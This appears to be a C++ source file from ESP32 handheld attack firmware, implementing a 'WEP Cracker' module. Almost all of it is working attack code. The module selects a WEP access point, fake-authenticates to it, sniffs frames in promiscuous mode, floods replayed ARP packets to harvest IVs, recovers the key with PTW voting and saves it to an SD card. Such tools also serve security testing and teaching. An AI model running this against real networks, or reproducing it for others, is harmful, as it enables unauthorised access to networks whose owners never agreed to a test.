static int      g_lastView = -1;
static const uint32_t IV_GOAL = 40000;

static void drawStaticCap(const Target& t) {
  Display& d = *g_disp; d.clear(WC_BG);
  uiHeader("WEP CRACK", t.ssid[0] ? t.ssid : "(hidden)");
  uiLabel(lay::px(d, 6), lay::px(d, 22), WC_GREY, "%02X:%02X:%02X:%02X:%02X:%02X ch%d",
          t.bssid[0], t.bssid[1], t.bssid[2], t.bssid[3], t.bssid[4], t.bssid[5], t.ch);
  d.drawRoundRect(lay::px(d, 6), lay::px(d, 56), wcW() - lay::px(d, 12), lay::px(d, 12), lay::px(d, 2), WC_GREY);
  uiFooter("ENTER replay  C crack  R reset  DEL quit");
}
static void drawStaticCracked(const Target& t) {
  Display& d = *g_disp; d.clear(WC_BG); int W = wcW();
  d.fillRect(0, 0, W, lay::px(d, 18), WC_OK);
  char hb[24]; snprintf(hb, sizeof hb, "KEY FOUND  %d bits", g_keyLen == 13 ? 104 : 40);
  d.setText(0x0000, WC_OK, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 3), hb);
  d.drawRoundRect(lay::px(d, 4), lay::px(d, 24), W - lay::px(d, 8), lay::px(d, 60), lay::px(d, 4), WC_OK);
  d.setText(WC_GREY, WC_BG, lay::body(d)); d.text(lay::px(d, 10), lay::px(d, 30), "HEX");
  char kh[48]; int o = 0;
  for (int i = 0; i < g_keyLen; i++) o += snprintf(kh + o, sizeof kh - o, "%02X%s", g_key[i], i + 1 < g_keyLen ? ":" : "");
  d.setText(WC_WHITE, WC_BG, lay::title(d)); d.text(lay::px(d, 10), lay::px(d, 40), kh);
  d.setText(WC_GREY, WC_BG, lay::body(d)); d.text(lay::px(d, 10), lay::px(d, 60), "ASCII");
  char ka[16]; for (int i = 0; i < g_keyLen; i++) ka[i] = (g_key[i] >= 32 && g_key[i] < 127) ? (char)g_key[i] : '.';
  ka[g_keyLen] = 0;
  d.setText(WC_ACC, WC_BG, lay::title(d)); d.text(lay::px(d, 10), lay::px(d, 70), ka);
  uiLabel(lay::px(d, 8), lay::px(d, 92), WC_GREY, "%s  %lu IV", t.ssid[0] ? t.ssid : "(hidden)", (unsigned long)g_uniqIv);
  uiLabel(lay::px(d, 8), lay::px(d, 104), WC_OK, "saved: /evil/wep/wep-keys.txt");
  uiFooter("DEL quit   ENTER toggle replay");
}
static void drawLiveCap() {
  Display& d = *g_disp; int W = wcW();
  pr(lay::px(d, 6), lay::px(d, 38), WC_ACC, WC_BG, lay::title(d), "40b %-6lu", (unsigned long)g_dataVotes);
  pr(lay::rx(d, 132), lay::px(d, 38), WC_WARN, WC_BG, lay::title(d), "104b %-5lu", (unsigned long)g_arpVotes);
  float fr = (float)g_dataVotes / (float)IV_GOAL; if (fr > 1) fr = 1;
  int fw = (int)((W - lay::px(d, 16)) * fr);
  if (fw > 0) d.fillRoundRect(lay::px(d, 8), lay::px(d, 58), fw, lay::px(d, 8), lay::px(d, 1), fr >= 1 ? WC_OK : WC_ACC);
  d.fillRect(0, lay::px(d, 74), W, lay::px(d, 14), WC_BG);
  uiChip(lay::px(d, 6), lay::px(d, 74),  g_haveArp ? "ARP OK" : "ARP..",   g_haveArp ? WC_OK : WC_WARN);
  uiChip(lay::px(d, 66), lay::px(d, 74), g_replay ? "REPLAY ON" : "REPLAY", g_replay ? WC_OK : WC_GREY);
  uiChip(lay::rx(d, 152), lay::px(d, 74), g_assoc ? "ASSOC" : "NO-ASSOC",   g_assoc ? WC_OK : WC_GREY);
  pr(lay::px(d, 6), lay::px(d, 92), WC_WHITE, WC_BG, lay::title(d), "iv %-6lu tx %-5lu", (unsigned long)g_uniqIv, (unsigned long)g_replayTx);
  pr(lay::px(d, 6), lay::px(d, 104), WC_GREY, WC_BG, lay::title(d), "t %-4lus heap %-3uk %c",
     (unsigned long)((millis() - g_t0) / 1000), (unsigned)(ESP.getFreeHeap() / 1024), spinChar());
  g_spin++;
}
static void drawCapture(const Target& t) {
  int view = g_cracked ? 1 : 0;
  if (view != g_lastView) { if (view) drawStaticCracked(t); else drawStaticCap(t); g_lastView = view; }
  if (!view) drawLiveCap();
}

}  // namespace wepcrack

// ===========================================================================
//  Module
// ===========================================================================
class WepCrackModule : public Module {
 public:
  const char* name() const override { return "WEP Cracker"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 55; }  // ~49K engine buffers

  bool enter(Context& ctx) override {
    using namespace wepcrack;
    g_disp = &ctx.display;
    // #113: drop any resident off-screen canvas (menu's transient 32K sprite) so
    // its block is available to these buffers; the module's own screens then draw
    // via the facade's banded fallback, never OOM.
    ctx.display.endBuffer();
    // Allocate the engine buffers on the CLEAN menu heap, BEFORE WiFi init fragments it. V2's
    // heavier IDF-3.3.10 WiFi stack (resident at boot) collapses the largest free block to ~30K,
    // so the OLD single 32K bloom calloc OOM'd every launch even with ~95K free. The bloom is now
    // TWO 16K blocks (WEP_BLOOM_HALF, see bloomByte) so nothing here needs a >16K contiguous hole.
    // Biggest first so they claim the larger holes before the smaller buffers chip at them.
    g_bloom  = (uint8_t*)calloc(WEP_BLOOM_HALF, 1);
    g_bloom2 = (uint8_t*)calloc(WEP_BLOOM_HALF, 1);
    g_q     = (Frame*)malloc(sizeof(Frame) * WEP_CAPQ);
    g_votes = (uint16_t*)calloc((size_t)WEP_KL * 256, sizeof(uint16_t));
    g_samp  = (uint8_t*)malloc((size_t)WEP_NSAMP * 80);
    g_targets = (Target*)calloc(32, sizeof(Target));
    g_cand    = (uint8_t (*)[WEP_CAND])calloc(WEP_KL, WEP_CAND);
    g_arp     = (uint8_t*)calloc(WEP_FRMAX, 1);
    if (!g_q || !g_bloom || !g_bloom2 || !g_votes || !g_samp || !g_targets || !g_cand || !g_arp) {
      freeBuffers();
      banner("WEP: OOM", "not enough RAM");
      oom_ = true; oomStart_ = millis(); return true;   // banner, auto-return ~1.2s or any key
    }
    radio().acquire(Radio::WIFI);   // WiFi up only after the big contiguous buffers are secured
    scanWep();
    sel_ = 0; top_ = 0;
    state_ = g_nTargets ? PICK : NO_TARGET;
    if (state_ == PICK) drawPick();
    else                drawNoTarget();
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace wepcrack;
    if (oom_) {  // V1: ~1200ms auto-return OR any key (kpAny)
      if (millis() - oomStart_ > 1200 || ctx.nav != Nav::NONE || ctx.key != 0) return Tick::DONE;
      return Tick::CONTINUE;
    }

    switch (state_) {
      case NO_TARGET:
        if (ctx.nav == Nav::BACK || ctx.key == '\b') return Tick::DONE;  // V1: BACKSPACE or '`' only
        return Tick::CONTINUE;

      case PICK:
        if (ctx.nav == Nav::BACK || ctx.key == '\b') return Tick::DONE;
        if (ctx.nav == Nav::UP)   { if (sel_ > 0) sel_--; drawPick(); }
        if (ctx.nav == Nav::DOWN) { if (sel_ + 1 < g_nTargets) sel_++; drawPick(); }
        if (ctx.nav == Nav::SELECT) startCapture();
        return Tick::CONTINUE;

      case CAPTURE:
        return captureTick(ctx);
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    using namespace wepcrack;
    (void)ctx;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    if (g_cap) { g_cap.flush(); g_cap.close(); }
    freeBuffers();
    g_disp = nullptr;
    radio().release();
  }

 private:
  enum State { NO_TARGET, PICK, CAPTURE };
  State state_ = PICK;
  bool  oom_ = false;
  uint32_t oomStart_ = 0;
  int   sel_ = 0, top_ = 0;

  void freeBuffers() {
    using namespace wepcrack;
    if (g_q)     { free(g_q);     g_q = nullptr; }
    if (g_bloom) { free(g_bloom); g_bloom = nullptr; }
    if (g_bloom2) { free(g_bloom2); g_bloom2 = nullptr; }
    if (g_votes) { free(g_votes); g_votes = nullptr; }
    if (g_samp)  { free(g_samp);  g_samp = nullptr; }
    if (g_targets) { free(g_targets); g_targets = nullptr; }
    g_nTargets = 0;
    if (g_cand)  { free(g_cand);  g_cand = nullptr; }
    if (g_arp)   { free(g_arp);   g_arp = nullptr; }
    g_haveArp = false; g_arpLen = 0;
  }

  void drawNoTarget() {
    using namespace wepcrack;
    Display& d = *g_disp; d.clear(WC_BG); uiHeader("WEP CRACKER");
    d.setText(WC_BAD, WC_BG, lay::big(d)); d.text(lay::px(d, 8), lay::px(d, 44), "No WEP AP");
    d.setText(WC_GREY, WC_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 76), "no WEP network in range");
    uiFooter("DEL: back");
  }

  void drawPick() {
    using namespace wepcrack;
    Display& d = *g_disp; d.clear(WC_BG);
    char hr[16]; snprintf(hr, sizeof hr, "%d WEP", g_nTargets);
    uiHeader("WEP TARGETS", hr);
    const int rows = 5;
    d.setText(WC_GREY, WC_BG, lay::title(d));
    const int rh = d.fontHeight() + lay::px(d, 7);   // title 12 + 7 = 19 on Cardputer
    const int y0 = lay::px(d, 22);
    if (sel_ < top_) top_ = sel_; if (sel_ >= top_ + rows) top_ = sel_ - rows + 1;
    for (int r = 0; r < rows; r++) {
      int i = top_ + r; if (i >= g_nTargets) break;
      int y = y0 + r * rh; bool on = (i == sel_);
      if (on) d.fillRoundRect(lay::px(d, 2), y - lay::px(d, 2), wcW() - lay::px(d, 4), rh - lay::px(d, 1), lay::px(d, 3), WC_HEAD);
      char nm[16]; snprintf(nm, sizeof nm, "%-13.13s", g_targets[i].ssid[0] ? g_targets[i].ssid : "(hidden)");
      d.setText(on ? WC_WHITE : WC_GREY, on ? WC_HEAD : WC_BG, lay::title(d)); d.text(lay::px(d, 6), y + lay::px(d, 1), nm);
      char ch[8]; snprintf(ch, sizeof ch, "c%-2d", g_targets[i].ch);
      d.setText(on ? WC_ACC : WC_GREY, on ? WC_HEAD : WC_BG, lay::title(d)); d.text(lay::rx(d, 150), y + lay::px(d, 1), ch);
      drawBars(wcW() - lay::px(d, 26), y, rssiBars(g_targets[i].rssi));
    }
    uiFooter("; / . select   ENTER run   DEL quit");
  }

  void startCapture() {
    using namespace wepcrack;
    const Target& t = g_targets[sel_];
    memcpy((void*)g_bssid, t.bssid, 6);
    g_rxData = g_rxWep = g_uniqIv = g_totIv = g_replayTx = 0;
    g_arpVotes = g_dataVotes = 0;
    g_qHead = g_qTail = 0; g_haveArp = false; g_arpLen = 0;
    memset(g_votes, 0, (size_t)WEP_KL * 256 * sizeof(uint16_t));
    g_nsamp = 0; g_cracked = false; g_keyLen = 0;

    WiFi.disconnect(true, false); WiFi.mode(WIFI_STA);
    esp_wifi_start();
    bands::ensureDualBand();   // accept the target AP's 5GHz channel (no-op elsewhere)
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(t.ch, WIFI_SECOND_CHAN_NONE);

    g_assoc = fakeAuth(t);                       // blocking, draws its own stages

    esp_wifi_set_promiscuous_rx_cb(&snifferCb);
    wifi_promiscuous_filter_t f; f.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&f);
    capOpen(t);

    g_replay = false;
    g_t0 = millis(); g_lastTx = g_lastDraw = g_lastFlush = 0; g_nextCrackIv = 15000;
    g_lastView = -1;
    state_ = CAPTURE;
    drawCapture(t);
  }

  Tick captureTick(Context& ctx) {
    using namespace wepcrack;
    const Target& t = g_targets[sel_];
    static wifi_promiscuous_filter_t f = { WIFI_PROMIS_FILTER_MASK_DATA };

    // drain ring: IV + pcap + PTW votes + samples + ARP detect (verbatim V1)
    // Bounded per call (sibling pattern): a sustained ARP-replay flood can otherwise keep the ring
    // non-empty and starve captureTick()/input. Draining <= WEP_CAPQ per tick keeps loop() responsive.
    int qGuard = 0;
    while (g_qTail != g_qHead && qGuard++ < WEP_CAPQ) {
      Frame& fr = g_q[g_qTail]; g_qTail = (uint16_t)((g_qTail + 1) % WEP_CAPQ);
      const uint8_t* p = fr.data; uint16_t len = fr.len;
      g_rxData++; g_rxWep++;
      int hl = hdrLen(p);
      int enc = (int)len - hl - 4;
      if (enc >= 10) {
        uint32_t iv = (uint32_t)p[hl] | ((uint32_t)p[hl + 1] << 8) | ((uint32_t)p[hl + 2] << 16);
        g_totIv++;
        bool isNew = !bloomSeenAdd(iv);
        if (isNew) {
          g_uniqIv++;
          const uint8_t* ct = p + hl + 4;
          uint8_t ivb[3] = { p[hl], p[hl + 1], p[hl + 2] };
          capFrame(p, (uint16_t)(len - 4));
          uint8_t ks6[6]; for (int k = 0; k < 6; k++) ks6[k] = ct[k] ^ SNAP6[k];
          ptwAddN(ivb, ks6, 4);
          g_dataVotes++;
          if (g_nsamp < WEP_NSAMP && enc >= 28 && enc <= 76) {
            uint8_t* sm = &g_samp[g_nsamp * 80];
            sm[0] = p[hl]; sm[1] = p[hl + 1]; sm[2] = p[hl + 2]; sm[3] = p[hl + 3];
            int cp = enc > 76 ? 76 : enc; memcpy(sm + 4, ct, cp);
            g_sampLen[g_nsamp] = (uint8_t)enc; g_nsamp++;
          }
          bool arpLike = (enc == 40 || enc == 44);
          if (arpLike) {
            uint8_t ks[15]; for (int k = 0; k < 15; k++) ks[k] = ct[k] ^ ARP_KNOWN[k];
            ptwAddN(ivb, ks, 13);
            g_arpVotes++;
            uint8_t tods = p[1] & 0x01; const uint8_t* a3 = p + 16;
            if (!g_haveArp && tods && isBcast(a3)) {
              int cl = (int)len - 4; if (cl > WEP_FRMAX) cl = WEP_FRMAX;
              memcpy(g_arp, p, cl); g_arpLen = (uint16_t)cl; g_haveArp = true;
            }
          }
        }
      }
    }
    if (g_cap && millis() - g_lastFlush > 1000) { g_cap.flush(); g_lastFlush = millis(); }

    if (g_replay && g_haveArp && millis() - g_lastTx >= 1) {
      esp_wifi_80211_tx(WIFI_IF_STA, g_arp, g_arpLen, false);
      esp_wifi_80211_tx(WIFI_IF_STA, g_arp, g_arpLen, false);
      g_replayTx += 2; g_lastTx = millis();
    }

    if (!g_cracked && g_dataVotes >= g_nextCrackIv) {
      g_nextCrackIv = g_dataVotes + 5000;
      if (ptwCrack(false)) saveKey(t);
      drawCapture(t);
    }

    if (millis() - g_lastDraw > 250) { drawCapture(t); g_lastDraw = millis(); }

    // input: ENTER toggle replay, 'c' deep crack, 'r' reset, BACK quit
    if (ctx.nav == Nav::SELECT) { g_replay = !g_replay; drawCapture(t); }
    if (ctx.key == 'r' || ctx.key == 'R' || ctx.nav == Nav::DOWN) {   // Nav alias for keyboard-less devices (StickS3/StickC/Fire)
      g_uniqIv = g_totIv = g_arpVotes = g_dataVotes = 0;
      g_nsamp = 0; g_cracked = false; g_nextCrackIv = 15000;
      memset(g_bloom, 0, WEP_BLOOM_HALF); memset(g_bloom2, 0, WEP_BLOOM_HALF); memset(g_votes, 0, (size_t)WEP_KL * 256 * sizeof(uint16_t));
      g_lastView = -1; drawCapture(t);
    }
    if ((ctx.key == 'c' || ctx.key == 'C' || ctx.nav == Nav::UP) && !g_cracked) {   // Nav alias for keyboard-less devices (StickS3/StickC/Fire)
      banner("Deep crack...", "PTW + key-ranking (please wait)");
      esp_wifi_set_promiscuous(false);
      bool ok = ptwCrack(true);
      esp_wifi_set_promiscuous(true);
      esp_wifi_set_promiscuous_filter(&f);
      esp_wifi_set_channel(t.ch, WIFI_SECOND_CHAN_NONE);
      if (ok) saveKey(t);
      else    banner("Not yet", "more IVs needed"), delay(1200);
      g_lastView = -1; drawCapture(t);
    }
    if (ctx.nav == Nav::BACK || ctx.key == '\b') {
      esp_wifi_set_promiscuous(false);
      if (g_cap) { g_cap.flush(); g_cap.close(); }
      if (g_cracked) banner("Key saved", "/evil/wep/wep-keys.txt");
      else           banner("Capture saved", "/evil/wep/ -> aircrack-ng (PTW)");
      delay(1600);   // V1: up to 40x40ms exit-banner hold
      return Tick::DONE;
    }
    return Tick::CONTINUE;
  }
};

}  // namespace evil

// Single-TU hygiene: all modules are included into one registry.cpp translation
// unit, so undefine the local macros to keep them from leaking into modules
// included after this header. Every use above is within this file.
#undef WEP_CAPQ
#undef WEP_FRMAX
#undef WEP_BLOOM_BYTES
#undef WEP_BLOOM_BITS
#undef WEP_BLOOM_HALF
#undef WEP_KL
#undef WEP_CAND
#undef WEP_NSAMP
#undef WC_BG
#undef WC_ACC
#undef WC_OK
#undef WC_WARN
#undef WC_BAD
#undef WC_GREY
#undef WC_WHITE
#undef WC_HEAD
